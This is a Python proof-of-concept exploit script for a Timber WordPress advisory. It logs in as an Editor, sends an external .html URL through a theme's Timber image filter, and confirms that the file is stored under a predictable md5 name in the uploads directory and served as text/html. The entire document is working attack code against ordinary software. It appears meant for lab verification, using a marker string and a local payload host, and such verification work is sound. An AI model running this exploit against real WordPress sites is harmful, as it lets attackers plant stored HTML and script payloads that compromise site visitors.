#!/usr/bin/env python3
"""GHSA-rp3j-7vhc-xj59 - Timber ImageHelper::sideload_image() stores non-image files.

The script logs in to WordPress as an Editor (who holds unfiltered_html on a
default single-site install), feeds an external .html URL through a theme's
Timber Twig image filter, and then fetches the predictable sideloaded file at
/wp-content/uploads/external/<md5(url)>.html.  If the target stored and serves
that file as text/html with the payload marker, the vulnerability is proven.

Usage: python3 -I poc.py <host> <port>

Environment:
  POC_USERNAME    WordPress user name (default: editor)
  POC_PASSWORD    WordPress password (default: $LAB_KEY)
  POC_HERO_PARAM  theme request parameter passed to the Timber filter (default: hero_url)
  POC_PAYLOAD_URL remote .html payload URL (default: http://payload:8080/payload.html)
"""

import hashlib
import http.cookiejar
import os
import sys
import urllib.error
import urllib.parse
import urllib.request

MARKER = "TIMBER_SIDELOAD_XSS_PROOF_7f3a9c"


def setting(name, default=None):
    value = os.environ.get(name)
    if value is None:
        value = default
    if not value:
        sys.stderr.write("missing setting: set the %s environment variable\n" % name)
        sys.exit(2)
    return value


class Client:
    def __init__(self, base):
        self.base = base.rstrip("/")
        self.jar = http.cookiejar.CookieJar()
        self.opener = urllib.request.build_opener(
            urllib.request.HTTPCookieProcessor(self.jar)
        )

    def request(self, path, data=None, headers=None):
        url = self.base + path
        req = urllib.request.Request(url, data=data, headers=headers or {})
        try:
            with self.opener.open(req, timeout=30) as resp:
                return resp.status, dict(resp.headers.items()), resp.read()
        except urllib.error.HTTPError as exc:
            return exc.code, dict(exc.headers.items()), exc.read()
        except (urllib.error.URLError, OSError) as exc:
            sys.stderr.write("request to %s failed: %s\n" % (url, exc))
            sys.exit(2)

    def logged_in(self):
        return any(c.name.startswith("wordpress_logged_in_") for c in self.jar)


def main():
    if len(sys.argv) != 3:
        sys.stderr.write("usage: python3 -I poc.py <host> <port>\n")
        return 2

    host, port = sys.argv[1], sys.argv[2]
    base = "http://%s:%s" % (host, port)

    username = setting("POC_USERNAME", "editor")
    password = setting("POC_PASSWORD", os.environ.get("LAB_KEY"))
    hero_param = setting("POC_HERO_PARAM", "hero_url")
    payload_url = setting("POC_PAYLOAD_URL", "http://payload:8080/payload.html")

    client = Client(base)

    # 1. Load the login form so WordPress sets its test cookie.
    status, _, _ = client.request("/wp-login.php")
    if status != 200:
        sys.stderr.write("unexpected status for /wp-login.php: %s\n" % status)
        return 2

    # 2. Log in as the Editor.
    form = urllib.parse.urlencode(
        {
            "log": username,
            "pwd": password,
            "wp-submit": "Log In",
            "redirect_to": "/wp-admin/",
            "testcookie": "1",
        }
    ).encode()
    status, _, _ = client.request(
        "/wp-login.php",
        data=form,
        headers={"Content-Type": "application/x-www-form-urlencoded"},
    )
    if not client.logged_in():
        sys.stderr.write(
            "login as %r failed (status %s); check POC_USERNAME/POC_PASSWORD\n"
            % (username, status)
        )
        return 2

    # 3. Make the theme pass the external URL through Timber's image filter.
    trigger = "/?%s=%s" % (hero_param, urllib.parse.quote(payload_url, safe=""))
    status, _, body = client.request(trigger)
    if status != 200:
        sys.stderr.write("unexpected status for the trigger request: %s\n" % status)
        return 2

    # 4. Fetch the predictable sideloaded file.
    name = hashlib.md5(payload_url.encode()).hexdigest() + ".html"
    upload_path = "/wp-content/uploads/external/" + name
    status, headers, body = client.request(upload_path)
    content_type = headers.get("Content-Type", headers.get("content-type", ""))

    if status == 200 and MARKER.encode() in body and "text/html" in content_type.lower():
        print(
            "ONEDAY-PROOF: %s served with HTTP 200 and Content-Type %s; "
            "the external .html payload was written into the uploads directory "
            "(md5 of the URL, marker %s)" % (upload_path, content_type, MARKER)
        )
        return 0

    if status in (200, 404):
        print(
            "not vulnerable: %s returned HTTP %s (Content-Type %s, marker present: %s)"
            % (upload_path, status, content_type, MARKER.encode() in body)
        )
        return 1

    sys.stderr.write("unexpected status for %s: %s\n" % (upload_path, status))
    return 2


if __name__ == "__main__":
    sys.exit(main())
